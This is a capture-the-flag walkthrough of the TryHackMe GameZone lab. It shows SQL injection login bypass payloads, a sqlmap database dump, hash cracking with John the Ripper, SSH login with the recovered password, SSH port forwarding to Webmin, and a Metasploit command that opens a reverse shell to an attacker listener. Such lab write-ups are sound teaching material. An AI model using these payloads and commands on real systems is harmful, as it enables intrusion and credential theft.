+++
title = "gamezone - Web-pentesting - tryhackme"
date = "2026-12-08"
author = "Silent Resistor"
+++

## 1. Obtaining access via SQLi
- In this task we will understand more about SQL (structured query language) and how you can potentially manipulate queries to communicate with the database.
- SQL is a standard language for storing, editing and retrieving data in databases. A query can look like so:
- `SELECT * FROM users WHERE username = :username AND password := password`
- In our GameZone machine, when you attempt to login, it will take your inputted values from your username and password, then insert them directly into the query above. If the query finds data, you'll be allowed to login otherwise it will display an error message.
- Here is a potential place of vulnerability, as you can input your username as another SQL query. This will take the query write, place and execute it.
- If we have our username as admin and our password as: `' or 1=1 -- -` it will insert this into the query and authenticate our session.
- The extra SQL we inputted as our password has changed the above query to break the initial query and proceed (with the admin user) if 1==1, then comment the rest of the query to stop it breaking.
```sql
SELECT * FROM users WHERE username = admin AND password :='' or 1=1 -- -
```
- Or we can do also play with the username, like here
```sql
SELECT * FROM users WHERE username ='' OR 1=1 -- - AND password = :password
```

## 2. Using SQL Map
- SQLMap is a popular open-source, automatic SQL injection and database takeover tool.
- There are many different types of SQL injection (boolean/time based, etc..) and SQLMap automates the whole process trying different techniques.
- We're going to use SQLMap to dump the entire database for GameZone.
- Using the page we logged into earlier, we're going point SQLMap to the game review search feature.
- Intercept the search query in the Burp suit, and save it as `request.txt`
```bash
sqlmap -r request.txt --dbms=mysql --dump
# -r uses the intercepted request you saved earlier
# --dbms tells SQLMap what type of database management system it is
# --dump attempts to outputs the entire database

# probably it will reveal all the dbs and tables
# Creds: agent47:ab5db915fc9cea6c78df88106c6500c57f2b52901ca6c0c6218f04122c3efd14
```

## 3. Cracking with John
- John the Ripper (JTR) is a fast, free and open-source password cracker. 
- We will use this program to crack the hash we obtained earlier. JohnTheRipper is 15 years old and other programs such as HashCat are one of several other cracking programs out there. 
- This program works by taking a wordlist, hashing it with the specified algorithm and then comparing it to your hashed password. If both hashed passwords are the same, it means it has found it. You cannot reverse a hash, so it needs to be done by comparing hashes.
- Save the earlier obtained hash earlier into `hash-agent47.txt`
```bash
john --wordlist=/usr/share/wordlists/rockyou.txt --formar=Raw-SHA256 hash-agent47.txt
# it will probably reveal the password.
# videogamer124

# now ssh into the machine with the passowrd
ssh agent47@10.48.176.163 #videogamer124
cat user.txt
```


## 4. Exposing the services with reverse SSH tunnels
```bash
#upon looking the running services using the ss
ss -tunapls

# it reveals that there is webserver running on port 10000,
# but its blocked by the firework to outside network
# Let port forward it from the local machine.

# On local machine
ssh -L 10000:localhost:10000 agent47@10.48.176.163 #videogamer124

# now open the browser in localmachine, and see `http://localhost:10000`
# you may see the webmin:1.580 running there.


```


## 5. Privilege Escalation with Metasploit
- Webmin can be loggined with the machine creds (agent47:videogamer124)
- Upon looking at the ExploitDB for Webmin:1.580, we found a exploit: `exploit/unix/webapp/webmin_show_cgi_exec`
```bash
# start the listener
msfconsole -q -x "\
    use exploit/unix/webapp/webmin_show_cgi_exec; \
    set payload exploit/unix/webapp/webmin_show_cgi_exec; \
    set LHOST 192.168.137.71; \
    set LPORT 4444; \
    set PASSWORD videogamer124; \
    set USERNAME agent47; \
    set RHOSTS localhost; \
    set RPORT 10000; \
    set SSL false; \
    exploit; \
    sessions 1"

# once you get the shell, lets stabilize it
python3 -c "import pty; pty.spawn('/bin/bash')"
export TERM=xterm
stty --all # check the rows and colums in your machine
stty rows 18 columns 100
```










